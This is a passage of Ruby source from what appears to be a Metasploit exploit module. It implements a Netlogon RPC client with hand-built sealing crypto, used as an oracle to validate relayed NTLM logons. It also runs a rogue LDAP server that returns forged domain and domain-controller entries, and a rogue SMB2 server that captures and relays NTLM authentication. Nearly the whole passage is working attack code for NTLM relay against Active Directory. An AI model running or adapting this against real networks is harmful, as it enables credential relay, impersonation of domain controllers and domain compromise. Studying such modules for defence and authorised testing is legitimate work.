      break if hnd == [0, 0, 0, 0, 0, 0, 0, 0, 0, 1].pack('V*')
    end

    begin
      epm_sock.close
    rescue StandardError
      nil
    end
    port
  rescue StandardError => e
    begin
      epm_sock&.close
    rescue StandardError
      nil
    end
    raise "EPM lookup failed: #{e.message}"
  end

  def nl_bind_netlogon
    port = epm_find_netlogon_port(rhost)
    raise 'Could not locate the Netlogon RPC endpoint via the endpoint mapper' unless port

    vprint_status("  Netlogon endpoint: #{rhost}:#{port}")

    @nl_sock = Rex::Socket::Tcp.create(
      'PeerHost' => rhost,
      'PeerPort' => port,
      'ConnectTimeout' => 10,
      'Context' => { 'Msf' => framework, 'MsfExploit' => self }
    )
    @nl_call_id = 1
    @nl_seq = 0
    @nl_sealed = false
    nl_rpc_bind(RubySMB::Dcerpc::Netlogon::UUID.dup, alter: false, auth: nil)
    @nl_dcerpc = :own
  end

  def nl_enable_sealing
    return if @nl_sealed

    auth = nl_auth_message(rogue_domain_short, @nl_comp_name_flat.upcase)
    nl_rpc_bind(RubySMB::Dcerpc::Netlogon::UUID.dup, alter: true, auth: auth)
    @nl_sealed = true
    @nl_seq = 0
    vprint_good('  Netlogon: RPC sealing enabled')
  end

  def nl_rpc_bind(uuid, alter:, auth:)
    body = ''.b
    body << [4280, 4280].pack('vv')
    body << [0].pack('V')
    body << [1, 0, 0].pack('CCv')
    body << [0, 1, 0].pack('vCC')
    body << nl_uuid_bin(uuid) << [1, 0].pack('vv')
    body << nl_uuid_bin(NDR_TRANSFER_SYNTAX_UUID) << [2, 0].pack('vv')

    trailer = ''.b
    if auth
      trailer << [NL_AUTHN_NETLOGON, NL_AUTHN_LEVEL_PRIVACY, 0, 0].pack('CCCC')
      trailer << [0].pack('V')
      trailer << auth
    end

    ptype = alter ? 14 : 11
    pkt = nl_rpc_header(ptype, body.bytesize + trailer.bytesize, auth ? auth.bytesize : 0)
    pkt << body << trailer
    @nl_sock.put(pkt)

    resp = nl_rpc_read
    ack_type = resp[2].ord
    expected = alter ? 15 : 12
    unless ack_type == expected
      raise "Netlogon #{alter ? 'alter_context' : 'bind'} rejected (ptype #{ack_type})"
    end

    resp
  end

  def nl_rpc_header(ptype, body_len, auth_len)
    hdr = ''.b
    hdr << [5, 0, ptype, 0x03].pack('CCCC')
    hdr << [0x10, 0, 0, 0].pack('CCCC')
    hdr << [16 + body_len, auth_len].pack('vv')
    hdr << [@nl_call_id].pack('V')
    hdr
  end

  def nl_rpc_read
    head = @nl_sock.timed_read(16, 30)
    raise 'Netlogon RPC: short header' if head.nil? || head.bytesize < 16

    frag = head[8, 2].unpack1('v')
    rest = ''.b
    while rest.bytesize < frag - 16
      chunk = @nl_sock.timed_read(frag - 16 - rest.bytesize, 30)
      raise 'Netlogon RPC: truncated fragment' if chunk.nil? || chunk.empty?

      rest << chunk
    end
    head + rest
  end

  def nl_call(opnum, stub)
    @nl_call_id += 1
    stub = stub.b

    if @nl_sealed
      pad = (4 - (stub.bytesize % 4)) % 4
      plain = stub + ("\xBB".b * pad)
      confounder = SecureRandom.random_bytes(8)
      sealed, signature = nl_seal(plain, confounder, @nl_seq, @nl_session_key)
      @nl_seq += 1

      body = [sealed.bytesize, 0, opnum].pack('Vvv') + sealed
      trailer = [NL_AUTHN_NETLOGON, NL_AUTHN_LEVEL_PRIVACY, pad, 0].pack('CCCC') +
                [0].pack('V') + signature
      pkt = nl_rpc_header(0, body.bytesize + trailer.bytesize, signature.bytesize)
      @nl_sock.put(pkt + body + trailer)
    else
      body = [stub.bytesize, 0, opnum].pack('Vvv') + stub
      @nl_sock.put(nl_rpc_header(0, body.bytesize, 0) + body)
    end

    resp = nl_rpc_read
    ptype = resp[2].ord
    if ptype == 3
      status = resp[24, 4].to_s.unpack1('V').to_i
      raise "Netlogon DCERPC fault 0x#{status.to_s(16).rjust(8, '0')}"
    end
    raise "Netlogon RPC: unexpected ptype #{ptype}" unless ptype == 2

    auth_len = resp[10, 2].unpack1('v')
    data = resp[24..] || ''.b
    return data if auth_len.zero?

    if data.bytesize < auth_len + 8
      raise "Netlogon RPC: body #{data.bytesize}B too short for #{auth_len}B verifier"
    end

    auth_value = data[-auth_len..]
    sec_trailer = data[-(auth_len + 8), 8]
    sec_pad = sec_trailer[2].ord
    sealed_data = data[0, data.bytesize - auth_len - 8]

    plain = nl_unseal(sealed_data, auth_value, @nl_session_key)
    @nl_seq += 1
    return plain if sec_pad.zero? || sec_pad >= plain.bytesize

    plain[0, plain.bytesize - sec_pad]
  end

  def nl_rpc(name, **)
    req = RubySMB::Dcerpc::Netlogon.const_get("#{name}Request").new(**)
    raw = nl_call(req.opnum, req.to_binary_s)
    raise "#{name}: empty response" if raw.nil? || raw.empty?

    RubySMB::Dcerpc::Netlogon.const_get("#{name}Response").read(raw)
  end

  def nl_primary_name
    "\\\\#{datastore['DC_NAME'].to_s.chomp('$')}"
  end

  def nl_get_capabilities
    ac = nl_compute_auth
    req = NetrLogonGetCapabilitiesRequest.new
    req.server_name = ''
    req.computer_name = @nl_comp_name_flat
    req.authenticator.credential = ac[:auth][0, 8]
    req.authenticator.timestamp = @nl_auth_ts
    req.return_authenticator.credential = "\x00".b * 8
    req.return_authenticator.timestamp = 0
    req.query_level = 1

    raw = nl_call(req.opnum, req.to_binary_s).to_s
    return if raw.bytesize < 4

    status = raw[-4, 4].unpack1('V')
    unless status.zero?
      vprint_warning("  Netlogon: GetCapabilities status 0x#{status.to_s(16).rjust(8, '0')}")
      return
    end

    vprint_good('  Netlogon: GetCapabilities STATUS_SUCCESS')
    cand = raw[0, 12].to_s
    if cand.bytesize == 12 && cand != ("\x00".b * 12)
      @nl_return_auth = cand
    end
  rescue StandardError => e
    vprint_warning("  Netlogon: GetCapabilities failed (#{e.class}: #{e.message})")
  end

  def nl_compute_auth
    ts = @nl_auth_ts
    low = @nl_auth_cred[0, 4].unpack1('V')
    seed_low = (low + ts) & 0xFFFFFFFF
    seed = [seed_low].pack('V') + @nl_auth_cred[4, 4]
    cred = nl_compute_credential(seed, @nl_session_key)
    @nl_auth_cred = [(seed_low + 1) & 0xFFFFFFFF].pack('V') + @nl_auth_cred[4, 4]
    { auth: cred + [ts].pack('V'), ret_auth: "\x00".b * 12 }
  end

  def nl_compute_credential(input8, session_key)
    k3 = nl_transform_key(session_key[0, 7])
    k4 = nl_transform_key(session_key[7, 7])
    nl_des_ecb(k4, nl_des_ecb(k3, input8))
  end

  def nl_session_key_strong(nt_hash_bin, client_challenge, server_challenge)
    inner = OpenSSL::Digest::MD5.digest("\x00".b * 4 + client_challenge + server_challenge)
    OpenSSL::HMAC.digest(OpenSSL::Digest.new('MD5'), nt_hash_bin, inner)
  end

  def nl_transform_key(key7)
    k = key7.b.bytes
    out = []
    out << (k[0] >> 1)
    out << (((k[0] & 0x01) << 6) | (k[1] >> 2))
    out << (((k[1] & 0x03) << 5) | (k[2] >> 3))
    out << (((k[2] & 0x07) << 4) | (k[3] >> 4))
    out << (((k[3] & 0x0F) << 3) | (k[4] >> 5))
    out << (((k[4] & 0x1F) << 2) | (k[5] >> 6))
    out << (((k[5] & 0x3F) << 1) | (k[6] >> 7))
    out << (k[6] & 0x7F)
    out.map { |b| (b << 1) & 0xFE }.pack('C*')
  end

  def nl_des_ecb(key, data)
    c = OpenSSL::Cipher.new('DES-ECB')
    c.encrypt
    c.key = key
    c.padding = 0
    c.update(data) + c.final
  end

  def nl_parse_samlogon(resp)
    return nil if resp.nil? || resp.length < 4

    err = resp[-4, 4].unpack1('V')
    unless err.zero?
      name = begin
        ::WindowsError::NTStatus.find_by_retval(err).first&.name
      rescue StandardError
        nil
      end
      print_error("  Netlogon: SamLogon failed 0x#{err.to_s(16).rjust(8, '0')}#{name ? " (#{name})" : ''}")
      return nil
    end
    vprint_good('  Netlogon: SamLogon returned STATUS_SUCCESS')

    @nl_return_auth = resp[4, 12] if resp.bytesize >= 16

    off = 16 + 8 + 120
    if resp.length < off + 16
      vprint_warning('  Netlogon: response too short for UserSessionKey')
      return "\x00".b * 16
    end

    resp[off, 16]
  end

  def nl_oracle_validate(domain_bytes, user_bytes, challenge, nt_resp, lm_resp)
    @nl_auth_ts = Time.now.to_i
    ac = nl_compute_auth

    domain = nl_to_utf8(domain_bytes)
    user = nl_to_utf8(user_bytes)

    req = NetrLogonSamLogonWithFlagsRequest.new
    req.logon_server = ''
    req.computer_name = @nl_comp_name_flat

    if @nl_return_auth
      nl_ptr(req.authenticator).credential = @nl_return_auth[0, 8]
      req.authenticator.timestamp = @nl_return_auth[8, 4].unpack1('V')
    else
      nl_ptr(req.authenticator).credential = ac[:auth][0, 8]
      req.authenticator.timestamp = @nl_auth_ts
    end
    nl_ptr(req.return_authenticator).credential = "\x00".b * 8
    req.return_authenticator.timestamp = 0

    req.logon_level = NETLOGON_NETWORK_TRANSITIVE_INFO
    req.validation_level = NETLOGON_VALIDATION_SAM_INFO4
    req.extra_flags = 0
    req.logon_information_tag = NETLOGON_NETWORK_TRANSITIVE_INFO

    net = nl_ptr(req.logon_network_transitive)
    net.identity.logon_domain_name = domain
    net.identity.parameter_control = 0x820
    net.identity.reserved_low = 0
    net.identity.reserved_high = 0
    net.identity.user_name = user
    net.identity.workstation = ''
    net.lm_challenge = challenge
    net.nt_challenge_response.assign_bytes(nt_resp || ''.b)
    net.lm_challenge_response.assign_bytes(lm_resp || ''.b)

    vprint_status("  Netlogon: SamLogon for #{domain}\\#{user}")
    resp = nl_call(req.opnum, req.to_binary_s)
    nl_parse_samlogon(resp)
  rescue StandardError => e
    print_error("  Netlogon validate error: #{e.class}: #{e.message}")
    nil
  end

  # --- Netlogon crypto helpers ---

  def nl_hmac_md5(key, data)
    OpenSSL::HMAC.digest(OpenSSL::Digest.new('MD5'), key, data)
  end

  def nl_rc4(key, data)
    c = OpenSSL::Cipher.new('RC4')
    c.encrypt
    c.key = key
    c.update(data) + c.final
  end

  def nl_rc4_encrypt(key, data)
    c = OpenSSL::Cipher.new('rc4')
    c.encrypt
    c.key = key
    c.update(data) + c.final
  rescue OpenSSL::Cipher::CipherError
    c = OpenSSL::Cipher.new('rc4')
    c.decrypt
    c.key = key
    c.update(data) + c.final
  end

  def nl_derive_sequence(seq)
    low = seq & 0xFFFFFFFF
    high = ((seq >> 32) & 0xFFFFFFFF) | 0x80000000
    [low, high].pack('NN')
  end

  def nl_signature_checksum(head8, message, confounder, key)
    md5 = OpenSSL::Digest.new('MD5')
    md5 << ("\x00".b * 4)
    md5 << head8
    md5 << confounder
    md5 << message
    nl_hmac_md5(key, md5.digest)[0, 8]
  end

  def nl_crypt_sequence(seq_bytes, checksum, key)
    k = nl_hmac_md5(nl_hmac_md5(key, "\x00".b * 4), checksum)
    nl_rc4(k, seq_bytes)
  end

  def nl_seal_key(key, derived_seq)
    xor_key = key.b.bytes.map { |b| b ^ 0xF0 }.pack('C*')
    nl_hmac_md5(nl_hmac_md5(xor_key, "\x00".b * 4), derived_seq)
  end

  def nl_seal(data, confounder, seq, key)
    head = [NL_SIGNATURE_HMAC_MD5, NL_SEAL_RC4, 0xFFFF, 0x0000].pack('vvvv')
    checksum = nl_signature_checksum(head, data, confounder, key)
    derived = nl_derive_sequence(seq)
    enc_seq = nl_crypt_sequence(derived, checksum, key)
    sk = nl_seal_key(key, derived)
    sealed_confounder = nl_rc4(sk, confounder)
    sealed_data = nl_rc4(sk, data)
    [sealed_data, head + enc_seq + checksum + sealed_confounder]
  end

  def nl_unseal(data, auth_value, key)
    enc_seq = auth_value[8, 8]
    checksum = auth_value[16, 8]
    confound = auth_value[24, 8]
    derived = nl_crypt_sequence(enc_seq, checksum, key)
    sk = nl_seal_key(key, derived)
    nl_rc4(sk, confound)
    nl_rc4(sk, data)
  end

  def nl_auth_message(domain, host)
    flags = NL_AUTH_MSG_NETBIOS_HOST | NL_AUTH_MSG_NETBIOS_DOMAIN
    buf = domain.b + "\x00".b + host.b + "\x00".b
    flags |= NL_AUTH_MSG_NETBIOS_HOST_UTF8
    buf += [host.bytesize].pack('C') + host.b + "\x00".b
    [0, flags].pack('VV') + buf
  end

  def nl_uuid_bin(str)
    p = str.delete('-')
    [p[0, 8].to_i(16)].pack('V') +
      [p[8, 4].to_i(16)].pack('v') +
      [p[12, 4].to_i(16)].pack('v') +
      [p[16, 4]].pack('H*') +
      [p[20, 12]].pack('H*')
  end

  def nl_ptr(field)
    field.instantiate_referent if field.respond_to?(:is_null_ptr?) && field.is_null_ptr?
    field
  end

  def nl_to_utf8(str)
    s = str.to_s
    return '' if s.empty?
    return s unless s.include?("\x00")

    s.b.dup.force_encoding('UTF-16LE').encode('UTF-8', invalid: :replace, undef: :replace)
  rescue StandardError
    s.b.delete("\x00")
  end

  def netlogon_relay(domain_bytes, user_bytes, lm_resp, nt_resp, challenge)
    @nl_mutex.synchronize do
      setup_netlogon_oracle unless @nl_dcerpc
      sk = nl_oracle_validate(domain_bytes, user_bytes, challenge, nt_resp, lm_resp)
      if sk
        vprint_good('Netlogon relay: validation succeeded')
        sk
      else
        print_error('Netlogon relay: validation failed')
        nl_oracle_reset
        nil
      end
    end
  rescue StandardError => e
    print_error("Netlogon relay error: #{e.class}: #{e.message}")
    @nl_mutex.synchronize { nl_oracle_reset }
    nil
  end

  # ===========================================================================
  # Rogue LDAP server
  # ===========================================================================

  def rogue_ldap_accept_loop(server)
    loop do
      client = server.accept
      ::Thread.new(client) { |c| handle_ldap_client(c) }
    rescue IOError
      break
    rescue StandardError => e
      vprint_error("Rogue LDAP accept error: #{e.message}")
    end
  rescue IOError
    # server closed
  end

  def handle_ldap_client(conn)
    vprint_status("Rogue LDAP: connection from #{begin
      conn.peeraddr[3]
    rescue StandardError
      'unknown'
    end}")
    Thread.current[:cg_ldap_challenge] = nil
    Thread.current[:cg_ldap_seal] = nil
    buf = ''.b

    loop do
      data = conn.readpartial(8192)
      break if data.nil? || data.empty?

      buf << data

      if Thread.current[:cg_ldap_seal]
        while buf.bytesize >= 4
          flen = buf[0, 4].unpack1('N').to_i
          break if flen <= 0 || flen > 0x100000
          break if buf.bytesize < 4 + flen

          frame = buf[4, flen]
          buf = buf[(4 + flen)..] || ''.b
          plain = ldap_unseal_message(frame)
          ldap_dispatch_messages(conn, plain)
        end
      else
        while buf.length >= 2
          if buf[0].ord != 0x30
            buf = ''.b
            break
          end

          msg_len, offset = ber_decode_length(buf, 1)
          total = offset + msg_len
          break if buf.length < total

          msg = buf[0...total]
          buf = buf[total..] || ''.b
          return unless ldap_dispatch_one(conn, msg)
        end
      end
    end
  rescue StandardError => e
    vprint_error("Rogue LDAP client error: #{e.class}: #{e.message}")
  ensure
    begin
      conn.close
    rescue StandardError
      nil
    end
  end

  def ldap_dispatch_messages(conn, plain)
    off = 0
    while off + 2 <= plain.bytesize
      break unless plain[off].ord == 0x30

      len, hdr = ber_decode_length(plain, off + 1)
      total = (hdr - off) + len
      break if off + total > plain.bytesize

      ldap_dispatch_one(conn, plain[off, total])
      off += total
    end
  end

  def ldap_dispatch_one(conn, msg)
    mid, tag, payload = ber_parse_message(msg)
    vprint_status("Rogue LDAP: message #{mid}, tag=0x#{tag.to_s(16)}")

    case tag
    when 0x60 # BindRequest
      handle_ldap_bind(conn, mid, payload)
    when 0x63 # SearchRequest
      handle_ldap_search(conn, mid, payload)
    when 0x42 # UnbindRequest
      return false
    end
    true
  end

  def handle_ldap_bind(conn, mid, payload)
    offset = 0
    _version, offset = ber_read_integer(payload, offset)
    _name, offset = ber_read_string(payload, offset)
    return simple_ldap_bind_response(conn, mid) if offset >= payload.length

    auth_tag = payload[offset].ord
    if auth_tag == 0xa3
      handle_sasl_bind(conn, mid, payload, offset)
    else
      simple_ldap_bind_response(conn, mid)
    end
  rescue StandardError => e
    vprint_error("Rogue LDAP bind error: #{e.message}")
  end

  def simple_ldap_bind_response(conn, mid)
    conn.write(build_ldap_bind_response(mid, 0, '', '', nil))
    vprint_good('Rogue LDAP: BindResponse sent (success)')
  end

  def handle_sasl_bind(conn, mid, payload, offset)
    offset += 1
    _mech_len, offset = ber_decode_length(payload, offset)
    mech_oid_len, offset = ber_decode_length(payload, offset + 1)
    offset += mech_oid_len

    creds = ''.b
    if offset < payload.length && payload[offset].ord == 0x04
      creds_len, offset = ber_decode_length(payload, offset + 1)
      creds = payload[offset, creds_len] || ''.b
    end

    if creds.start_with?("NTLMSSP\x00".b) && creds.length >= 12
      ntlm_msg_type = creds[8, 4].unpack1('V')

      if ntlm_msg_type == 1
        challenge = build_ldap_ntlm_challenge
        conn.write(build_ldap_bind_response(mid, 14, '', '', challenge))
        vprint_good('Rogue LDAP: NTLM challenge sent')
      elsif ntlm_msg_type == 3
        user_name = ntlm_field(creds, 40, 36)
        domain_name = ntlm_field(creds, 32, 28)
        nt_resp = ntlm_field(creds, 24, 20)
        lm_resp = ntlm_field(creds, 16, 12)
        vprint_good("Rogue LDAP: NTLM type 3 for #{nl_to_utf8(domain_name)}\\#{nl_to_utf8(user_name)}")

        challenge = Thread.current[:cg_ldap_challenge] || @ldap_challenge || ("\x00".b * 8)

        if @ntlm_validate
          sk = netlogon_relay(domain_name, user_name, lm_resp, nt_resp, challenge)
          if sk
            enc_len = creds[52, 2].unpack1('v').to_i
            enc_off = creds[56, 4].unpack1('V').to_i
            enc_key = begin
              creds[enc_off, enc_len]
            rescue StandardError
              nil
            end
            session_key = enc_key && enc_key.bytesize == 16 ? nl_rc4_encrypt(sk, enc_key) : sk

            conn.write(build_ldap_bind_response(mid, 0, '', '', nil))
            vprint_good('Rogue LDAP: NTLM auth success')

            flags = creds[60, 4].unpack1('V').to_i
            unless (flags & 0x00000020).zero? && (flags & 0x00000010).zero?
              ldap_arm_sealing(session_key)
            end
          else
            conn.write(build_ldap_bind_response(mid, 49, '', '', nil))
            print_warning('Rogue LDAP: NTLM auth failed')
          end
        else
          conn.write(build_ldap_bind_response(mid, 0, '', '', nil))
          vprint_good('Rogue LDAP: NTLM auth accepted (no validation)')
        end
      else
        conn.write(build_ldap_bind_response(mid, 49, '', '', nil))
      end
    else
      conn.write(build_ldap_bind_response(mid, 14, '', '', nil))
    end
  rescue StandardError => e
    vprint_error("Rogue LDAP SASL bind error: #{e.message}")
  end

  def build_ldap_ntlm_challenge
    c = ::OpenSSL::Random.random_bytes(8)
    Thread.current[:cg_ldap_challenge] = c
    @ldap_challenge = c
    vprint_status("Rogue LDAP: server challenge #{c.unpack1('H*')}")
    build_ntlm_challenge_for_spnego(c)
  end

  def build_ldap_bind_response(mid, result_code, matched_dn, error_msg, credentials = nil)
    seq = ''.b
    seq << [0x0a].pack('C') << ber_encode_length(1) << [result_code].pack('C')
    seq << [0x04].pack('C') << ber_encode_length(matched_dn.bytesize) << matched_dn
    seq << [0x04].pack('C') << ber_encode_length(error_msg.bytesize) << error_msg
    if credentials
      seq << [0x87].pack('C') << ber_encode_length(credentials.bytesize) << credentials
    end
    ber_build_message(mid, 0x61, seq)
  end

  def handle_ldap_search(conn, mid, payload)
    offset = 0
    base_dn, offset = ber_read_string(payload, offset)
    _scope, offset = ber_read_integer(payload, offset)
    _deref, offset = ber_read_integer(payload, offset)
    _sizelimit, offset = ber_read_integer(payload, offset)
    _timelimit, offset = ber_read_integer(payload, offset)
    _typesonly, offset = ber_read_boolean(payload, offset)

    # Skip filter
    if offset < payload.length
      offset += 1
      flen, offset = ber_decode_length(payload, offset)
      offset += flen
    end

    wanted = []
    if offset < payload.length && payload[offset].ord == 0x30
      offset += 1
      alen, offset = ber_decode_length(payload, offset)
      aend = offset + alen
      while offset < aend && offset < payload.length
        name, offset = ber_read_string(payload, offset)
        break if name.nil?

        wanted << name
      end
    end

    vprint_status("Rogue LDAP: SearchRequest base=#{base_dn.inspect} attrs=#{wanted.inspect}")

    if base_dn.to_s.empty?
      send_rootdse_response(conn, mid)
    else
      send_dc_principal_response(conn, mid, base_dn)
    end
  end

  def send_rootdse_response(conn, mid)
    dn = rogue_domain_dn
    host = @rogue_computer_name.to_s.chomp('$')
    config_dn = "CN=Configuration,#{dn}"

    entries = {
      '' => {
        'defaultNamingContext' => [dn],
        'rootDomainNamingContext' => [dn],
        'configurationNamingContext' => [config_dn],
        'schemaNamingContext' => ["CN=Schema,#{config_dn}"],
        'namingContexts' => [dn, config_dn, "CN=Schema,#{config_dn}"],
        'dnsHostName' => ["#{host}.#{datastore['DOMAIN']}"],
        'ldapServiceName' => ["#{datastore['DOMAIN']}:#{host.downcase}$@#{datastore['DOMAIN'].upcase}"],
        'supportedSASLMechanisms' => %w[GSSAPI GSS-SPNEGO EXTERNAL DIGEST-MD5],
        'supportedLDAPVersion' => %w[3 2],
        'supportedCapabilities' => %w[
          1.2.840.113556.1.4.800
          1.2.840.113556.1.4.1670
          1.2.840.113556.1.4.1791
          1.2.840.113556.1.4.1935
        ],
        'domainFunctionality' => ['7'],
        'forestFunctionality' => ['7'],
        'domainControllerFunctionality' => ['7']
      }
    }

    send_ldap_search_entries(conn, mid, entries)
  end

  def send_dc_principal_response(conn, mid, _base_dn)
    dn = rogue_domain_dn
    target_cn = @rogue_target_dc_sam.chomp('$')
    target_dns = @rogue_target_dc_dns || "#{target_cn}.#{datastore['DOMAIN']}"

    sid_bin =
      if @rogue_target_dc_sid.is_a?(String) && !@rogue_target_dc_sid.start_with?('S-')
        @rogue_target_dc_sid.b
      elsif @rogue_target_dc_sid.to_s.start_with?('S-')
        sid_string_to_binary(@rogue_target_dc_sid)
      elsif @rogue_domain_sid
        sid_string_to_binary("#{@rogue_domain_sid}-1000")
      end

    vprint_status("Rogue LDAP: returning DC principal #{@rogue_target_dc_sam} (#{target_dns})")

    entries = {
      "CN=#{target_cn},CN=Computers,#{dn}" => {
        'objectClass' => %w[top person organizationalPerson user computer],
        'cn' => [target_cn],
        'sAMAccountName' => [@rogue_target_dc_sam],
        'objectSid' => [sid_bin].compact,
        'objectGUID' => ["\x00".b * 16],
        'userAccountControl' => ['532480'],
        'objectCategory' => ["CN=Computer,CN=Schema,CN=Configuration,#{dn}"],
        'dNSHostName' => [target_dns],
        'servicePrincipalName' => ["HOST/#{target_dns}", "HOST/#{target_cn}"]
      }
    }

    send_ldap_search_entries(conn, mid, entries)
  end

  def send_ldap_search_entries(conn, mid, entries)
    entries.each do |entry_dn, attrs|
      seq = ''.b
      attrs.each do |key, values|
        vals = values.is_a?(Array) ? values : [values]
        val_seq = ''.b
        vals.each { |v| val_seq << ber_encode_string(v.to_s) }
        seq << ber_encode_sequence([ber_encode_string(key), ber_encode_set([val_seq])])
      end

      entry = ''.b
      entry << ber_encode_string(entry_dn)
      entry << ber_encode_sequence([seq])

      msg = ber_build_message(mid, 0x64, entry)
      ldap_send(conn, msg)
    end

    done_msg = ber_build_message(mid, 0x65, ber_encode_search_result_done(0))
    ldap_send(conn, done_msg)
    vprint_good("Rogue LDAP: SearchResponse sent (#{entries.length} entries)")
  end

  def ldap_arm_sealing(session_key)
    md5 = ->(d) { OpenSSL::Digest::MD5.digest(d) }
    Thread.current[:cg_ldap_seal] = {
      client_sign: md5.call(session_key + NTLM_SIGN_C2S),
      server_sign: md5.call(session_key + NTLM_SIGN_S2C),
      client_seal: ntlm_rc4_handle(md5.call(session_key + NTLM_SEAL_C2S)),
      server_seal: ntlm_rc4_handle(md5.call(session_key + NTLM_SEAL_S2C)),
      cseq: 0,
      sseq: 0
    }
    vprint_good('Rogue LDAP: SASL sealing armed')
  end

  def ntlm_rc4_handle(key)
    c = OpenSSL::Cipher.new('RC4')
    c.encrypt
    c.key = key
    c
  end

  def ldap_seal_message(plain)
    st = Thread.current[:cg_ldap_seal]
    sealed = st[:server_seal].update(plain)
    mac = OpenSSL::HMAC.digest(OpenSSL::Digest.new('MD5'), st[:server_sign],
                               [st[:sseq]].pack('V') + plain)[0, 8]
    checksum = st[:server_seal].update(mac)
    sig = [1].pack('V') + checksum + [st[:sseq]].pack('V')
    st[:sseq] += 1
    [sig.bytesize + sealed.bytesize].pack('N') + sig + sealed
  end

  def ldap_unseal_message(frame)
    st = Thread.current[:cg_ldap_seal]
    plain = st[:client_seal].update(frame[16..].to_s)
    st[:client_seal].update(frame[4, 8].to_s)
    st[:cseq] += 1
    plain
  end

  def ldap_send(conn, data)
    st = Thread.current[:cg_ldap_seal]
    conn.write(st ? ldap_seal_message(data) : data)
  end

  # ===========================================================================
  # Rogue SMB/LSA server
  # ===========================================================================

  def rogue_smb_accept_loop(server)
    loop do
      client = server.accept
      ::Thread.new(client) { |c| handle_smb_client(c) }
    rescue IOError
      break
    rescue StandardError => e
      vprint_error("Rogue SMB accept error: #{e.message}")
    end
  rescue IOError
    # server closed
  end

  def handle_smb_client(conn)
    vprint_status("Rogue SMB: connection from #{begin
      conn.peeraddr[3]
    rescue StandardError
      'unknown'
    end}")
    Thread.current[:cg_signing_key] = nil
    Thread.current[:cg_smb_challenge] = nil
    session_key = nil
    signing_key = nil
    smb2_negotiated = false

    loop do
      nb_data = conn.read(4)
      break if nb_data.nil? || nb_data.length < 4

      nb_len = nb_data.unpack1('N')
      break if nb_len > 0x100000

      pkt = conn.read(nb_len)
      break if pkt.nil? || pkt.length < nb_len

      # SMB1 negotiate -> redirect to SMB2
      if pkt[0, 4] == "\xff\x53\x4d\x42".b
        unless smb2_negotiated
          handle_smb2_negotiate(conn, pkt, 0)
          smb2_negotiated = true
        end
        next
      end

      break if pkt.length < SMB2_HDR_SIZE
      break if pkt[0, 4] != SMB2_MAGIC

      command = pkt[12, 2].unpack1('v')
      msg_id = pkt[24, 8].unpack1('Q<')

      case command
      when 0x00 # NEGOTIATE
        unless smb2_negotiated
          handle_smb2_negotiate(conn, pkt, msg_id)
          smb2_negotiated = true
        end
      when 0x01 # SESSION_SETUP
        session_key, signing_key, _is_signed = handle_smb2_session_setup(conn, pkt, msg_id)
      when 0x03 # TREE_CONNECT
        handle_smb2_tree_connect(conn, pkt, msg_id)
      when 0x05 # CREATE
        handle_smb2_create(conn, pkt, msg_id)
      when 0x08 # READ
        handle_smb2_read(conn, pkt, msg_id)
      when 0x09 # WRITE
        handle_smb2_write(conn, pkt, msg_id, session_key, signing_key)
      when 0x06 # CLOSE
        handle_smb2_close(conn, pkt, msg_id)
      when 0x0B # IOCTL
        handle_smb2_ioctl(conn, pkt, msg_id)
      when 0x02 # LOGOFF
        handle_smb2_logoff(conn, pkt, msg_id)
        break
      when 0x04 # TREE_DISCONNECT
        handle_smb2_tree_disconnect(conn, pkt, msg_id)
      else
        session_id = pkt[40, 8].unpack1('Q<')
        tree_id = pkt[36, 4].unpack1('V')
        send_smb2_error(conn, msg_id, 0xC00000BB, session_id, command, tree_id)
      end
    end
  rescue IOError, Errno::ECONNRESET, Errno::EPIPE => e
    vprint_status("Rogue SMB: client disconnected (#{e.class})")
  rescue StandardError => e
    print_error("Rogue SMB client error: #{e.class}: #{e.message}")
  ensure
    begin
      conn.close
    rescue StandardError
      nil
    end
  end

  def handle_smb2_negotiate(conn, _pkt, msg_id)
    @smb2_server_guid = SecureRandom.random_bytes(16)
    @smb2_session_id ||= rand(1..0xFFFFFFFFFFFFFFFF)
    @smb_pending_challenge = generate_ntlm_challenge

    spnego_init = build_spnego_negotiate_init

    body = ''.b
    body << [65].pack('v')
    body << [1].pack('v')
    body << [0x0202].pack('v')
    body << [0].pack('v')
    body << @smb2_server_guid
    body << [0].pack('V')
    body << [0x10000].pack('V')
    body << [0x10000].pack('V')
    body << [0x10000].pack('V')
    body << [0].pack('Q<')
    body << [0].pack('Q<')

    sec_offset = SMB2_HDR_SIZE + body.length + 8
    body << [sec_offset].pack('v')
    body << [spnego_init.length].pack('v')
    body << [0].pack('V')

    hdr = build_smb2_header(command: 0x0000, status: 0, credits: 1, flags: 0x0001, msg_id: msg_id, tree_id: 0, session_id: 0)
    send_smb2_packet(conn, hdr + body + spnego_init)
    vprint_good('Rogue SMB: NegotiateResponse sent')
  end

  def handle_smb2_session_setup(conn, pkt, msg_id)
    req_body = pkt[SMB2_HDR_SIZE..]
    sec_buf_offset = begin
      req_body[12, 2].unpack1('v')
    rescue StandardError
      0
    end
    sec_buf_length = begin
      req_body[14, 2].unpack1('v')
    rescue StandardError
      0
    end
    security_buffer = begin
      pkt[sec_buf_offset, sec_buf_length]
    rescue StandardError
      ''.b
    end
    session_id = pkt[40, 8].unpack1('Q<')

    ntlm_blob = extract_ntlmssp(security_buffer)
    if ntlm_blob.nil?
      send_smb2_error(conn, msg_id, 0xC000000D, session_id)
      return [nil, nil, false]
    end

    ntlm_type = ntlm_blob[8, 4].unpack1('V')

    if ntlm_type == 1
      challenge = @smb_pending_challenge || generate_ntlm_challenge
      @smb_pending_challenge = nil
      spnego = build_spnego_challenge(challenge)

      body = ''.b
      body << [9].pack('v')
      body << [0].pack('v')
      body << [SMB2_HDR_SIZE + 8].pack('v')
      body << [spnego.length].pack('v')
      body << spnego

      hdr = build_smb2_header(command: 0x0001, status: 0xC0000016, credits: 1, flags: 0x0001, msg_id: msg_id, tree_id: 0, session_id: @smb2_session_id)
      send_smb2_packet(conn, hdr + body)
      vprint_good('Rogue SMB: NTLM challenge sent')
      return [nil, nil, false]

    elsif ntlm_type == 3
      vprint_good('Rogue SMB: NTLM authenticate received')
      sess_key, sign_key = relay_ntlm_auth(ntlm_blob)
      if sess_key.nil?
        print_error('Rogue SMB: NTLM validation failed')
        send_smb2_error(conn, msg_id, 0xC000006D, session_id)
        return [nil, nil, false]
      end

      spnego = build_spnego_accept_completed
      body = ''.b
      body << [9].pack('v')
      body << [0].pack('v')
      body << [SMB2_HDR_SIZE + 8].pack('v')
      body << [spnego.length].pack('v')
      body << spnego

      Thread.current[:cg_signing_key] = sign_key
      hdr = build_smb2_header(command: 0x0001, status: 0, credits: 1, flags: 0x0001, msg_id: msg_id, tree_id: 0, session_id: session_id)
